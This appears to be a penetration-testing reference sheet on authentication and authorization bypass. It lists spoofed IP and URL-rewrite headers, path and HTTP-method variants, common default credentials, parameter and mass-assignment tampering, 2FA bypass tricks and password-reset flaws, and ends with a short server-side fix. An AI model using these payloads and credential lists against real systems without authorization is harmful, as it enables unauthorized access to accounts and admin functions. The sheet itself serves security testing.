# Authentication & authorization bypass — techniques

## Access-control header tricks (for 401/403 endpoints)
Add one of these (the `auth-403-bypass` active workflow automates them):
```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Forwarded-Host: localhost
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Custom-IP-Authorization: 127.0.0.1
Referer: https://TARGET/admin
```

## Path / method bypasses
```
/admin        -> /admin/        /admin/.        /admin//        /admin/..;/
/admin        -> /ADMIN  /Admin  /admin%20  /admin%09  /admin?  /admin#  /admin.json
GET /admin    -> POST /admin   HEAD   OPTIONS   TRACE   PUT   PATCH   GETX (unknown verb)
```

## Default / weak credentials (try first, non-destructive)
```
admin:admin        admin:password       admin:admin123
admin:            (blank)               root:root
administrator:administrator             guest:guest
test:test          demo:demo            admin:changeme
tomcat:tomcat      user:user            admin:letmein
```
(For a real app, use SecLists `Passwords/Default-Credentials/*`.)

## Logic & flow bypasses (manual)
- **Forced browsing:** navigate straight to a post-auth URL without logging in.
- **Parameter tampering:** `role=user` → `role=admin`, `isAdmin=false` → `true`,
  `step=3` skip, `?debug=true`, `?admin=1`.
- **Mass assignment:** add `{"role":"admin"}` / `{"is_admin":true}` to a profile-update JSON.
- **Response tampering:** a `{"success":false}` 200 that the client trusts → flip it in a
  Match & Replace rule to see if the client unlocks (confirms client-side-only control).
- **2FA bypass:** reuse the pre-2FA session, brute the OTP (no rate limit), skip the 2FA step,
  or change `verified=false`→`true`.

## Password reset flaws
- Host-header poisoning (reset link points to attacker host) — see `host-header-injection`.
- Reset token: predictable, not invalidated after use, not tied to the user (IDOR on token),
  leaked in the response or Referer.

**Fix:** enforce authZ server-side on the canonical route for every object and action; never
trust client-supplied role/IP/flags; rate-limit and bind tokens to users + expiry.
